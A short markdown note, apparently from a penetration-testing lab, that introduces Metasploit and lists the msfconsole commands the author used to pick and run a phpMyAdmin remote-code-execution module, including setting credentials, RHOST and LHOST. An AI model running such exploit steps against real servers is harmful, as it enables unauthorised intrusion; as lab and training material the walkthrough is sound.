# Metasploit
Metasploit is a penetration testing framework that comes preinstalled on Kali Linux. It is on open source software filled with pre-existing exploits. It is used to probe systematic vulnerabilities on networks and servers.
## Step by step of how I exploited PHPMyadmin via Metasploit
1. Open Metasploit
*  `sudo msfconsole`
2. Find a phpmyadmin exploit
*  `search phpmyadmin`
3. Choose exploit to use
*  I chose the 6th one in this case as it was for RCE
* `use 6`
4. Show what options need to be input to use the exploit
* `options`
5. Enter your necessary input for options
* For the exploit I chose, I needed to enter the USERNAME, PASSWORD, RHOST, and LHOST
* ex: `set USERNAME gandalf`
* ex: `set LHOST wg0`
6. Run Exploit
## [Full tutorial](https://github.com/rapid7/metasploit-framework/wiki/Using-Metasploit#getting-started)
* `exploit`

